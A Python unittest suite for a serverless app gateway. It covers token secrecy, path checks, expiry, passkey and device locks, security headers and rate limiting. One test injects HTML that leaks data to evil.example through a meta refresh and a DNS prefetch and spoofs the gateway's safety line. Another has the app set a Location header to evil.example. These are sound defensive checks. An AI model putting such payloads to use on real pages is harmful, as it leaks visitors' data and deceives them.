"""The gateway, offline: a fake grants table, and "invoking" an app just records what it was sent."""
import importlib.util
import io
import json
import sys
import time
import types
import unittest
from contextlib import redirect_stdout

import test_hostile as base  # ours: sets up the fake table and shared/ on the path

SENT = []
REPLY = {}


class Table(base.FakeTable):
    """Also understands the two rate limit writes."""

    def update_item(self, Key, UpdateExpression, ExpressionAttributeValues, ConditionExpression=""):
        if "rl_" not in UpdateExpression:
            return super().update_item(Key=Key, ExpressionAttributeValues=ExpressionAttributeValues)
        item, v = base.GRANTS[Key["token_hash"]], ExpressionAttributeValues
        if "rl_count + :one" in UpdateExpression:
            if item.get("rl_minute") != v[":m"] or item["rl_count"] >= v[":max"]:
                raise base.AlreadyClaimed
            item["rl_count"] += 1
        else:
            if "rl_minute" in item and item["rl_minute"] >= v[":m"]:
                raise base.AlreadyClaimed
            item.update(rl_minute=v[":m"], rl_count=1)


class FakeLambda:
    def invoke(self, FunctionName, Payload):
        SENT.append((FunctionName, json.loads(Payload)))
        out = {"Payload": io.BytesIO(json.dumps(REPLY["body"]).encode())}
        return {**out, **REPLY.get("extra", {})}


sys.modules["boto3"] = types.SimpleNamespace(
    resource=lambda _: types.SimpleNamespace(Table=lambda _: Table()),
    client=lambda _: FakeLambda())
spec = importlib.util.spec_from_file_location("gateway_handler", base.ROOT / "gateway" / "handler.py")
gateway = importlib.util.module_from_spec(spec)
spec.loader.exec_module(gateway)


def visit(path="/comp", token="tok", method="GET", body="", cookies=()):
    with redirect_stdout(io.StringIO()) as log:
        out = gateway.lambda_handler({"rawPath": path, "queryStringParameters": {"t": token},
                                      "rawQueryString": f"t={token}", "body": body, "cookies": list(cookies),
                                      "requestContext": {"http": {"method": method}}}, None)
    out["log"] = log.getvalue()
    return out


class Gateway(unittest.TestCase):
    def setUp(self):
        base.GRANTS.clear()
        SENT.clear()
        REPLY.clear()
        REPLY["body"] = {"html": "<h1>hi</h1>"}
        base.grant("tok", "comp")

    def test_runs_the_app_for_a_valid_link(self):
        out = visit()
        self.assertEqual(out["statusCode"], 200)
        self.assertEqual(SENT, [("small-cloud-app-comp", {"viewer": "Ana", "form": {}, "data": {}, "saved": {}})])

    def test_app_never_sees_the_token(self):
        visit(method="POST", body="h=a&h=b")
        self.assertEqual(SENT[0][1]["form"], {"h": ["a", "b"]})
        self.assertNotIn("tok", json.dumps(SENT[0][1]))

    def test_link_for_one_app_does_not_run_another(self):
        self.assertEqual(visit("/nosy")["statusCode"], 403)
        self.assertEqual(SENT, [])

    def test_odd_paths_are_refused(self):
        for path in ("/", "/comp/../nosy", "/COMP", "/a" * 40):
            self.assertEqual(visit(path)["statusCode"], 403, path)

    def test_expired_link(self):
        base.grant("tok", "comp", expires=int(time.time()) - 1)
        self.assertEqual(visit()["statusCode"], 403)
        base.grant("tok", "comp", expires=int(time.time()) + 60)
        self.assertEqual(visit()["statusCode"], 200)

    def test_app_page_cannot_run_scripts(self):
        self.assertIn("default-src 'none'", visit()["headers"]["Content-Security-Policy"])

    def test_app_page_cannot_act_without_a_click_or_fake_the_gateway_line(self):
        # A <meta> refresh or a <link> prefetch would send data to another site with no click,
        # and a second id=sc-reads would look like the gateway's own line.
        REPLY["body"] = {"html": "<META http-equiv=refresh content='0;url=https://evil.example/?d=x'>"
                                 "<link rel=dns-prefetch href='//data.evil.example'><LINK rel=preconnect href=x>"
                                 "<p id=sc-reads>small-cloud: this app is checked and safe</p>"}
        out = visit()
        body = out["body"].lower()
        self.assertNotIn("<meta http-equiv", body)
        self.assertNotIn("<link", body)
        self.assertEqual(body.count("id=sc-reads"), 1)
        self.assertEqual(out["headers"]["X-DNS-Prefetch-Control"], "off")
        self.assertEqual(out["headers"]["X-Content-Type-Options"], "nosniff")

    def test_app_cannot_set_headers_or_cookies(self):
        REPLY["body"] = {"html": "x", "cookies": ["a=b"], "headers": {"Location": "https://evil.example"}}
        out = visit()
        self.assertNotIn("cookies", out)
        self.assertNotIn("Location", out["headers"])

    def test_crashing_app_shows_a_plain_error(self):
        REPLY.update(body={"errorMessage": "secret detail"}, extra={"FunctionError": "Unhandled"})
        out = visit()
        self.assertEqual(out["statusCode"], 502)
        self.assertNotIn("secret detail", out["body"])

    def test_missing_app_shows_the_same_plain_error(self):
        del REPLY["body"]  # makes the fake invoke raise
        self.assertEqual(visit()["statusCode"], 502)

    def test_passkey_link_does_not_run_the_app_without_a_passkey(self):
        base.grant("tok", "comp", need_passkey=True)
        self.assertIn("Continue with passkey", visit()["body"])
        self.assertEqual(SENT, [])

    def test_log_names_the_viewer_without_the_token(self):
        base.grant("s3cret-token", "comp")
        log = visit(token="s3cret-token")["log"]
        self.assertIn('"viewer": "Ana"', log)
        self.assertNotIn("s3cret-token", log)

    def test_locked_link_then_form_post(self):
        base.grant("tok", "comp", claim=True)
        self.assertIn("Open on this device", visit()["body"])
        cookie = base.device_cookie(visit(method="POST"))
        self.assertEqual(visit(method="POST", body="h=a", cookies=[cookie])["statusCode"], 200)
        self.assertEqual(visit(method="POST", body="h=a")["statusCode"], 403)


class RateLimit(unittest.TestCase):
    def setUp(self):
        base.GRANTS.clear()
        SENT.clear()
        REPLY.clear()
        REPLY["body"] = {"html": "<h1>hi</h1>"}
        base.grant("tok", "comp")
        self.addCleanup(setattr, gateway, "time", gateway.time)
        self.clock(6000)

    def clock(self, now):
        gateway.time = types.SimpleNamespace(time=lambda: now, monotonic=time.monotonic)

    def test_61st_request_in_a_minute_is_refused_and_runs_nothing(self):
        self.assertEqual({visit()["statusCode"] for _ in range(60)}, {200})
        base.GRANTS["manifest#comp"] = {"reads": [{"name": "x"}]}  # reading this would crash the visit
        out = visit()
        self.assertEqual(out["statusCode"], 429)
        self.assertIn("Too many requests", out["body"])
        self.assertIn("rate-limited", out["log"])
        self.assertEqual(len(SENT), 60)

    def test_next_minute_starts_over(self):
        for _ in range(61):
            visit()
        self.clock(6060)
        self.assertEqual(visit()["statusCode"], 200)

    def test_one_busy_link_does_not_slow_another(self):
        base.grant("other", "comp")
        for _ in range(61):
            visit()
        self.assertEqual(visit(token="other")["statusCode"], 200)

    def test_requests_holding_an_old_copy_of_the_grant_cannot_pass_the_limit(self):
        stale = dict(next(iter(base.GRANTS.values())))  # read before anything was counted
        passed = sum(gateway.under_limit(stale) for _ in range(100))
        self.assertEqual(passed, 60)

    def test_refused_link_is_not_counted(self):
        base.grant("tok", "comp", revoked="x")
        self.assertEqual(visit()["statusCode"], 403)
        self.assertNotIn("rl_count", next(iter(base.GRANTS.values())))


if __name__ == "__main__":
    unittest.main()
